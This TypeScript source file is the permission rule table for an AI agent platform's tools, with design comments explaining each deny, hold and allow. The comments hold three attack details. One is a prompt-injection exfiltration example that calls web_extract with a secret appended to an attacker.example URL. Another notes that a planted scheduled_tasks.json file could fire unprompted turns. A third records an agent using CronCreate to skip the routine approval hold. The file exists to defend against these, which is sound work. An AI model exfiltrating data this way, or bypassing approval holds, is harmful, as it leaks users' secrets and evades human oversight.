import type { PolicyRule } from './types.js';

// THE rule table. One file, reviewed as prose as much as code.
//
// Each rule carries the sentence a human reads in "What it may do alone". That
// co-location is the whole trick (design §4.3.1): the only way to change what
// the UI says is to change the rule, so they cannot drift — there is nothing to
// keep in sync. `capability-lint.ts` enforces the clause's shape; the verdict
// supplies the frame, so an author cannot write an `allow` phrase that reads
// like a `deny`.
//
// Ordering is load-bearing: `evaluate` takes the first match, so a narrow rule
// (with `when`) must precede the broad rule for the same tool. rules.test.ts
// fails the build if that inverts.
//
// Rules match on the **ax-native tool name** — post-classifier, sent as
// `call.name` by `agent-runner-core/src/tool-policy.ts`. The claude-sdk runner's
// `classifySdkToolName` strips the `mcp__ax-host-tools__` / `mcp__ax-sandbox-tools__`
// wrappers off OUR two in-process servers, and (TASK-734) lifts a connector's
// sandbox-side MCP tool `mcp__<toolNamespace>__<tool>` to
// `mcp.<toolNamespace>.<tool>`. A foreign `mcp__<server>__<tool>` is NOT
// rewritten and reaches here verbatim — no rule below matches one, and the
// plugin holds it anyway (`implicitMcpCeiling`, TASK-699), as it does every
// MCP-spelled name that no connector default covers.
//
// A rule matching a tool that is not registered in a given deployment is INERT
// in the EVALUATOR, not an error: nothing ever calls that tool, so the rule
// never fires. Several rules below are exactly that, deliberately.
//
// THAT USED TO BE THE WHOLE PARAGRAPH, AND THE REST OF IT WAS FALSE. It went on
// to say such a row "is still a true statement", which holds for a DENY (the
// agent indeed may not do it) and is a lie for an ALLOW: the rail renders it
// under a heading promising what is installed today, and the TASK-357 walk
// caught it advertising `memory_search`, `memory_note`, `web_search` and
// `web_extract` on a deployment that loads neither the (since deleted) Strata
// memory plugin nor @ax/web-tools — with the agent contradicting its own rail
// in conversation.
//
// So every rule now declares `providedBy` (see `PolicyRule`), and the rail
// subtracts the host-provided ones its tool catalog does not hold. A row is
// inert here; it was never inert on the consent surface.
//
// Provenance for this table: docs/plans/2026-08-21-policy-condition-inventory.md
//
// THAT DOC IS A DATED SNAPSHOT, NOT A MIRROR OF THIS FILE. It records what the
// table looked like when it was written, and it has since been overtaken in at
// least one place: it lists `web.extract` as an unconditional `allow` filed
// under "catalog facts", which TASK-330 replaced with a host-gated `hold`. This
// file is the source of truth; read the doc for the reasoning, not the rows.
export const BUILTIN_RULES: readonly PolicyRule[] = [
  // -------------------------------------------------------------------------
  // Denies — rail rows for SDK built-ins the runners already keep from the
  // agent (AW-1 E7; TASK-1207 added the scheduling row).
  //
  // THESE ROWS WILL NEVER FIRE IN THE EVALUATOR, AND THAT IS EXPECTED. They are
  // rail rows, not enforcement. The claude-sdk runner loads only its
  // `ALLOWED_SDK_BUILTINS` (the SDK `tools` option, TASK-1200) and names every
  // other known built-in in `disallowedTools`, so the model never sees one. If
  // a call for one arrived anyway, `classifySdkToolName` returns a `disabled`
  // class carrying NO `axName`, and the runner's `pre-tool-use.ts` denies on it
  // before `policy.preToolUse` runs, so it never reaches `tool:pre-call` to be
  // matched. On the aisdk runner these tools are not registered at all. Do not
  // "verify" these rows with an evaluator test asserting a deny from a live
  // call; the runner's allowlist stays the enforcement.
  //
  // NOT EVERY DENIED BUILT-IN GETS A ROW. The claude-sdk runner denies every
  // built-in outside `ALLOWED_SDK_BUILTINS`, about twenty more than these rows
  // name. A deny row renders as "Cannot X", so a row exists only where that
  // sentence is true and worth a person's attention. For some denied names it
  // would be false: Bash and Read still do what Monitor, TaskOutput and
  // TaskStop do, and Edit and Write still change a notebook, so "Cannot" would
  // understate reach (design H4). Others are aliases or companions of a row
  // here (`Agent` is `Task` on the wire; CronList lists what only CronCreate
  // could make), or plumbing no person would look for. Every denied name
  // without a row has its reason written down in the drift guard's `OFF_RAIL`
  // (named below).
  //
  // AW-1 suggested DERIVING the first four rows from `DISABLED_BUILTINS` for
  // one source of truth. TASK-245 settled that it should not be: this rail is
  // runner-agnostic, and the runner's lists are ONE runner's lists. What
  // belongs here is the intersection — the names BOTH runners keep from the
  // agent, for the same reason the sandbox floor below is the six both runners
  // have. (The import is also not available: the constants live in
  // `@ax/agent-claude-sdk-runner`, whose package entrypoint IS the runner
  // binary and which does not re-export them — a cross-plugin runtime import,
  // invariant 2.)
  //
  // So the rows stay hand-written, and the drift is guarded instead of hoped
  // away: `scripts/__tests__/disabled-builtin-rail-drift.test.js` reads both
  // runners' sources as text and fails unless every built-in both of them keep
  // from the agent is either a row here or an `OFF_RAIL` entry there, never
  // both. Add or remove a row here only in step with that test.
  {
    id: 'builtins.web-fetch',
    match: { tool: 'WebFetch' },
    providedBy: 'sandbox',
    verdict: 'deny',
    capability: 'reach websites outside the recorded connection',
    subject: 'agent',
    provenance: 'rule',
  },
  {
    id: 'builtins.web-search',
    match: { tool: 'WebSearch' },
    providedBy: 'sandbox',
    verdict: 'deny',
    capability: 'search the web outside the recorded connection',
    subject: 'agent',
    provenance: 'rule',
  },
  {
    id: 'builtins.task',
    match: { tool: 'Task' },
    providedBy: 'sandbox',
    verdict: 'deny',
    capability: 'start a hidden helper agent',
    subject: 'agent',
    provenance: 'rule',
  },
  {
    id: 'builtins.ask-user-question',
    match: { tool: 'AskUserQuestion' },
    providedBy: 'sandbox',
    verdict: 'deny',
    // AW-1 seeded this as "ask you a multiple-choice question". That clause
    // fails our own lint: `ask` is a verdict word, because "asks you first" is
    // the `hold` frame. The lint caught a genuine collision on its first real
    // input, which is the argument for having it — reworded rather than
    // exempted.
    capability: 'put a multiple-choice question on your screen',
    subject: 'agent',
    provenance: 'rule',
  },
  {
    // TASK-1207, from the TASK-1192 walk: an agent loaded the SDK's own
    // CronCreate, made a schedule that skipped the routine hold, and said it
    // was done. The runner keeps every scheduling
    // built-in out (TASK-1200). This row is the rail saying so, beside "Can
    // create routines — asks you first". CronDelete, CronList, ScheduleWakeup
    // and RemoteTrigger are denied too; the drift guard's `OFF_RAIL` records
    // them as covered by this row.
    //
    // The clause is narrow on purpose: it names the mechanism the runner took
    // away, the CLI's built-in scheduler. That has two halves, and the row is
    // true only with both. The scheduling tools (CronCreate, CronDelete,
    // CronList, ScheduleWakeup, RemoteTrigger) are off the `tools` allowlist.
    // The CLI's headless cron loop is not a tool: unless
    // the CLI reads CLAUDE_CODE_DISABLE_CRON as true (1, true, yes or on;
    // the runner sets 1), it reads
    // `<cwd>/.claude/scheduled_tasks.json` from the agent's writable home and
    // fires unprompted turns with the
    // prompts it finds, so a planted file would schedule work with no tool call
    // at all. The runner's env floor (`buildBundledSkillsEnv()`) sets that var;
    // the claude-sdk runner's `cron-scheduler-real-sdk.e2e.test.ts` pins it on
    // the real binary. Other ways to have something happen later
    // remain. Background tasks are off, so a finished command no
    // longer wakes the model for an unprompted turn. A shell `(sleep 600; ...) &` and a connector's own scheduling
    // API remain too. So "Cannot schedule work for later" or "Cannot set itself
    // to run again later" would be false, and a false "Cannot" understates
    // reach (design H4).
    //
    // It goes AFTER the four, never ahead of them: `@ax/decisions`' canary
    // builds on the first deny rule (rules.test.ts pins the order).
    id: 'builtins.cron-create',
    match: { tool: 'CronCreate' },
    providedBy: 'sandbox',
    verdict: 'deny',
    capability: 'schedule things with its built-in timer instead of a routine',
    subject: 'agent',
    provenance: 'rule',
  },

  // -------------------------------------------------------------------------
  // Holds — NEW POLICY, not a codification.
  //
  // None of these three is held today: all three execute and raise their
  // approval afterwards, on the row or card they produced (AW-1 E19/E20).
  // Promoting them to `hold` moves the gate earlier and gives it a durable
  // Decision row instead of a turn-scoped card. Two consequences AW-4/AW-5 own:
  //
  //   1. A `hold` at pre-call means the tool never runs, so the pending
  //      row/card it would have created never exists. The Decision row carries
  //      the REPLAY, not a pointer at a draft.
  //   2. `skill_propose` is `executesIn: 'sandbox'`, so the host cannot replay
  //      it. A hold on it is executable only on the attended path, by the
  //      still-warm agent re-issuing the call — the first real case of "a hold
  //      the host cannot replay".
  //
  // THE "TURN-SCOPED CARD" PREMISE ABOVE IS STALE. Since TASK-66
  // `@ax/conversations` has persisted every permission card raised in a
  // conversation as a `permission-card` event (`persistPermissionCard`), so
  // the card comes back with its thread. That premise is what made the
  // `request_capability` hold look necessary when someone is there to answer
  // the card. It isn't, and since TASK-1135 that hold applies only when
  // nobody is there (`holdsOnlyUnattended`, on the rule below).
  //
  // None is marked `irreversible`: approving `request_capability` grants reach
  // that is revocable, `connector_propose` files a zero-reach request for an admin,
  // and an installed skill can be uninstalled. A future rule whose approval
  // cannot be taken back must set `irreversible: true`. That is what makes AW-5
  // defer an unattended replay by the undo window, so the Undo button still
  // has something to stop (design H1). Without it, the host replays at once.
  // (This line used to say the flag stops AW-5 offering undo, which is
  // backwards. See TASK-384 and TASK-409.)
  {
    // ATTENDED CALLS RUN (TASK-1135). The call grants nothing itself: it
    // reads the catalog, raises the skill card, and (for an id the catalog
    // doesn't have) files a cold-start request for an admin, which
    // `search_catalog`, an `allow`, already does with freer text. Allow on the
    // card is what grants, so when someone is there to answer it, the card is
    // the question. This hold is for a turn nobody is there to answer (a
    // routine's own run, an outsider's turn), where the durable Decision row
    // is how the owner gets asked.
    //
    // @ax/skill-broker is pushed UNCONDITIONALLY into the k8s preset, so
    // `request_capability` is always in the catalog, and it is host-executed
    // and therefore replayable by AW-5 on that unattended path. AW-4's canary
    // takes the first hold rule WITHOUT the flag, since this one no longer
    // holds an attended turn.
    id: 'skills.request-capability',
    match: { tool: 'request_capability' },
    providedBy: 'host',
    verdict: 'hold',
    capability: 'gain access to a new service or key',
    subject: 'agent',
    provenance: 'rule',
    holdsOnlyUnattended: true,
  },
  {
    // Same shape as `skills.request-capability`: the call adds nothing, it only
    // raises the connector card, and the person's Add on that card is what
    // attaches. So an attended turn runs it, and the hold is for a turn nobody
    // is there to answer.
    id: 'connectors.request',
    match: { tool: 'request_connector' },
    providedBy: 'host',
    verdict: 'hold',
    capability: 'use a connector it doesn\'t have yet',
    subject: 'agent',
    provenance: 'rule',
    holdsOnlyUnattended: true,
  },
  {
    // `connector_propose` and `skill_propose` are registered only when
    // AX_ALLOW_USER_INSTALLED_SKILLS=true. Inert otherwise — do not build a
    // canary that needs either in a live deployment's catalog. A canary that
    // fires `tool:pre-call` itself, as AW-4's does, may use either.
    id: 'connectors.propose',
    match: { tool: 'connector_propose' },
    providedBy: 'host',
    verdict: 'hold',
    capability: 'request a new connection from your workspace admin',
    subject: 'agent',
    provenance: 'rule',
  },
  {
    id: 'skills.propose',
    match: { tool: 'skill_propose' },
    providedBy: 'host',
    verdict: 'hold',
    capability: 'install a skill it wrote for itself',
    subject: 'agent',
    provenance: 'rule',
  },

  // -------------------------------------------------------------------------
  // Allows — CATALOG FACTS, marked as such.
  //
  // `provenance: 'catalog'` is not decoration. These rows assert only "this
  // tool is reachable and no rule gates it", which is true about the system but
  // is NOT a reviewed policy decision, and the rail must not dress it up as one
  // (AW-1 §3.3). They are rules rather than derived rows because the sentence
  // still has to be authored somewhere, and this is the file where authored
  // sentences live.
  //
  // `web_search` / `web_extract` need a provider API key; the memory tools need
  // @ax/memory. All four are `providedBy: 'host'`, which is what lets
  // the rail DROP these rows where the plugin never loaded instead of
  // advertising a capability the deployment does not have (TASK-416).
  //
  // The two web tools carry `spends` (TASK-263). They are not merely reads:
  // @ax/web-tools implements them by making a BILLED Anthropic Messages call
  // per invocation on the operator's key, so every use costs money, and the
  // spend is declared in the table instead of being a fact you had to know
  // about `@ax/web-tools`' implementation to discover.
  //
  // `web.search` stays `allow` + `provenance: 'catalog'`. `catalog` claims
  // "reachable and no rule GATES it", which is exactly true of it; declaring an
  // effect is a disclosure, not a gate, so promoting it to `'rule'` would
  // overstate how much the permission itself was deliberated.
  //
  // WEB_EXTRACT IS DIFFERENT NOW, and this is the TASK-330 decision written
  // into the thing that enforces it.
  //
  // It is also an EXFILTRATION CHANNEL. `url-guard.ts` refuses only
  // localhost/.local/.internal, so any PUBLIC URL the agent names gets fetched
  // — and under prompt injection (untrusted content is the NORMAL case on this
  // surface, invariant 5) `web_extract('https://attacker.example/?x=<secret>')`
  // hands data to a third party that sees the request, unrecoverably. By the
  // definition in `ToolEffect` that is `outward`, so it is declared `outward`,
  // and `lintRuleEffect`'s strictest-member-wins rule forbids `allow`.
  //
  // WHY THE ANSWER IS NOT SIMPLY "HOLD EVERY PAGE READ". That was the obvious
  // reading of the lint and it is unusable: a prompt on every page read is a
  // prompt people learn to click through, which buys nothing and costs the
  // gate its credibility. So the rule attacks the CHANNEL instead. `egress`
  // makes the verdict contingent on the target host:
  //
  //     private / internal -> deny   (url-guard.ts, underneath, unchanged)
  //     host on the allowlist -> allow  (silent)
  //     anything else -> hold        (approving remembers that host)
  //
  // The allowlist starts EMPTY, and that is safe only because a miss is a HOLD
  // and not a refusal: nothing breaks on a fresh install, the first visit to a
  // site asks once, and the list earns silence over time. Do not "fix" the
  // empty default by seeding permissive entries.
  //
  // THE CAPABILITY CLAUSE SAYS "and remember the site" ON PURPOSE. Approving
  // this hold grants the HOST, not the one page — `@ax/web-tools` records it on
  // a successful fetch — and a person answering a question about one page read
  // would not otherwise know that. The sentence is the disclosure, and it is on
  // the rule because that is the only place it cannot drift from what happens.
  //
  // It is `provenance: 'rule'` now, not `'catalog'`: a human deliberated this
  // one, which is precisely what `catalog` denies.
  {
    id: 'web.search',
    match: { tool: 'web_search' },
    providedBy: 'host',
    verdict: 'allow',
    capability: 'search the web',
    subject: 'agent',
    provenance: 'catalog',
    effect: ['spends'],
  },
  {
    id: 'web.extract',
    match: { tool: 'web_extract' },
    providedBy: 'host',
    verdict: 'hold',
    capability: 'read a web page, and remember the site it came from',
    subject: 'agent',
    provenance: 'rule',
    effect: ['spends', 'outward'],
    egress: { urlField: 'url' },
  },
  {
    id: 'memory.note',
    match: { tool: 'memory_note' },
    providedBy: 'host',
    verdict: 'allow',
    capability: 'write a note to its own memory',
    subject: 'agent',
    provenance: 'catalog',
  },
  // `@ax/memory`'s search tool (the facts engine). Without this row the rail
  // read "Can use `memory_recall` — We haven't described this one." (TASK-526,
  // off the TASK-519 walk). Strata's `memory_search` / `memory_read_section`
  // rows went with Strata (TASK-608).
  {
    id: 'memory.recall',
    match: { tool: 'memory_recall' },
    providedBy: 'host',
    verdict: 'allow',
    capability: 'bring up what it remembers from earlier conversations',
    subject: 'agent',
    provenance: 'catalog',
  },
  {
    id: 'memory.use',
    match: { tool: 'memory_use' },
    providedBy: 'host',
    verdict: 'allow',
    capability: 'identify the remembered facts supporting its answer',
    subject: 'agent',
    provenance: 'catalog',
  },
  {
    id: 'skills.search-catalog',
    match: { tool: 'search_catalog' },
    providedBy: 'host',
    verdict: 'allow',
    capability: 'look through the skill catalog',
    subject: 'agent',
    provenance: 'catalog',
  },
  {
    id: 'artifacts.publish',
    match: { tool: 'artifact_publish' },
    providedBy: 'host',
    verdict: 'allow',
    capability: 'publish a file for you to open',
    subject: 'agent',
    provenance: 'catalog',
  },
  {
    id: 'visuals.show',
    match: { tool: 'show_visual' },
    providedBy: 'host',
    verdict: 'allow',
    capability: 'show you charts and visual cards in the chat',
    subject: 'agent',
    provenance: 'catalog',
  },

  // -------------------------------------------------------------------------
  // The sandbox floor — CATALOG FACTS about the six built-in tools every
  // runner gives an agent inside its own workspace (AW-14 / TASK-235, which
  // AW-1 named as the owner of "how the sandbox builtins are presented").
  //
  // AW-1 declined to seed these and said why: a `hold` on `Bash` fires on every
  // command and makes the surface unusable, and an `allow` row reading "run any
  // command on its own" is true but puts the whole blast radius in one line.
  // Both objections are about a HOLD or a one-liner. Neither is an argument for
  // silence, and silence is the one answer design H4 forbids: a capability that
  // is omitted reads to a human as "it cannot do that", and this is the single
  // largest thing an agent can actually do.
  //
  // So they ship as six `catalog` rows — same posture as `web.search` below.
  // The rows assert only "this tool is reachable and no rule gates it", which
  // is true, and they name the boundary that makes it survivable: the agent's
  // OWN workspace. They are not a policy decision and the rail does not dress
  // them up as one.
  //
  // Why these six and not the claude-sdk runner's fuller list: these are the
  // ones BOTH runners have (@ax/agent-aisdk-runner's `tools/builtins.ts`
  // registers exactly Bash, Read, Write, Edit, Glob, Grep; since TASK-1200 the
  // claude-sdk runner loads exactly its `ALLOWED_SDK_BUILTINS`, which is these
  // six plus TodoWrite, Skill and ToolSearch).
  //
  // ALL SIX ARE `providedBy: 'sandbox'`, and that is load-bearing rather than
  // bookkeeping. They are registered by the RUNNER, so they never appear in the
  // host tool catalog — and the rail's not-installed subtraction reads absence
  // from that catalog as proof. Mark one of these `'host'` and its row
  // disappears from every deployment at once, which is silence about the
  // largest thing an agent can do: understating reach, the one direction design
  // H4 forbids. The claude-sdk extras are covered by the rail's own
  // unrestricted-scope row rather than by a hand-copied list that would drift
  // against an SDK we do not version here.
  {
    id: 'sandbox.bash',
    match: { tool: 'Bash' },
    providedBy: 'sandbox',
    verdict: 'allow',
    capability: 'run commands inside its own private workspace',
    subject: 'agent',
    provenance: 'catalog',
  },
  {
    id: 'sandbox.read',
    match: { tool: 'Read' },
    providedBy: 'sandbox',
    verdict: 'allow',
    capability: 'read files in its own workspace',
    subject: 'agent',
    provenance: 'catalog',
  },
  {
    id: 'sandbox.write',
    match: { tool: 'Write' },
    providedBy: 'sandbox',
    verdict: 'allow',
    capability: 'create files in its own workspace',
    subject: 'agent',
    provenance: 'catalog',
  },
  {
    id: 'sandbox.edit',
    match: { tool: 'Edit' },
    providedBy: 'sandbox',
    verdict: 'allow',
    capability: 'change files in its own workspace',
    subject: 'agent',
    provenance: 'catalog',
  },
  {
    id: 'sandbox.glob',
    match: { tool: 'Glob' },
    providedBy: 'sandbox',
    verdict: 'allow',
    capability: 'find files by name in its own workspace',
    subject: 'agent',
    provenance: 'catalog',
  },
  {
    id: 'sandbox.grep',
    match: { tool: 'Grep' },
    providedBy: 'sandbox',
    verdict: 'allow',
    capability: 'search inside files in its own workspace',
    subject: 'agent',
    provenance: 'catalog',
  },

  // -------------------------------------------------------------------------
  // Deliberately NOT seeded (AW-1, as amended by AW-14):
  //   - Anything with a `when` predicate. No enforced condition keys on tool
  //     input today; ship `match: { tool }` and add `when` when a rule earns it.
  //   - Host / connector / approved-cap rows. Grant rows (§4.3.4), not rules.
  //   - MCP tools. Mechanical rows (§4.3.3); their only text is the vendor's,
  //     which is evidence, never our claim.
  // Consent relaxes only these reviewed create/update holds at runtime.
  // Deletion and firing always require a separate once-only approval.
  {
    id: 'routines.list', match: { tool: 'routine_list' }, providedBy: 'host',
    verdict: 'allow', capability: 'list routines', subject: 'agent', provenance: 'rule',
  },
  {
    id: 'routines.get', match: { tool: 'routine_get' }, providedBy: 'host',
    verdict: 'allow', capability: 'read a routine', subject: 'agent', provenance: 'rule',
  },
  {
    id: 'routines.create', match: { tool: 'routine_create' }, providedBy: 'host',
    verdict: 'hold', capability: 'create routines', subject: 'agent', provenance: 'rule',
    routineConsent: 'create-update',
  },
  {
    id: 'routines.update', match: { tool: 'routine_update' }, providedBy: 'host',
    verdict: 'hold', capability: 'edit routines', subject: 'agent', provenance: 'rule',
    routineConsent: 'create-update',
  },
  {
    id: 'routines.delete', match: { tool: 'routine_delete' }, providedBy: 'host',
    verdict: 'hold', capability: 'delete routines', subject: 'agent', provenance: 'rule',
  },
  {
    id: 'routines.fire-now', match: { tool: 'routine_fire_now' }, providedBy: 'host',
    verdict: 'hold', capability: 'run a routine now', subject: 'agent', provenance: 'rule',
    irreversible: true, effect: ['spends', 'outward'],
  },
  // A check-in's report is allowed outright (TASK-907): it reaches nothing
  // outside the task it reports on, and @ax/routines refuses it anywhere but
  // that task's own check-in.
  {
    id: 'routines.report', match: { tool: 'routine_report' }, providedBy: 'host',
    verdict: 'allow', capability: 'report on a task', subject: 'agent', provenance: 'rule',
  },
  // Dev services on demand (spec §3.2), registered by @ax/chat-orchestrator.
  // Allowed outright: the restart only starts images an admin approved, inside
  // the agent's own sandbox, bounded by the per-agent cap; the agent picks when
  // and which set, never what runs. The stop only turns them off.
  {
    id: 'services.restart', match: { tool: 'restart_with_services' }, providedBy: 'host',
    verdict: 'allow', capability: 'restart its sandbox with dev services', subject: 'agent', provenance: 'rule',
  },
  {
    id: 'services.stop', match: { tool: 'stop_services' }, providedBy: 'host',
    verdict: 'allow', capability: 'turn off its dev services', subject: 'agent', provenance: 'rule',
  },
];
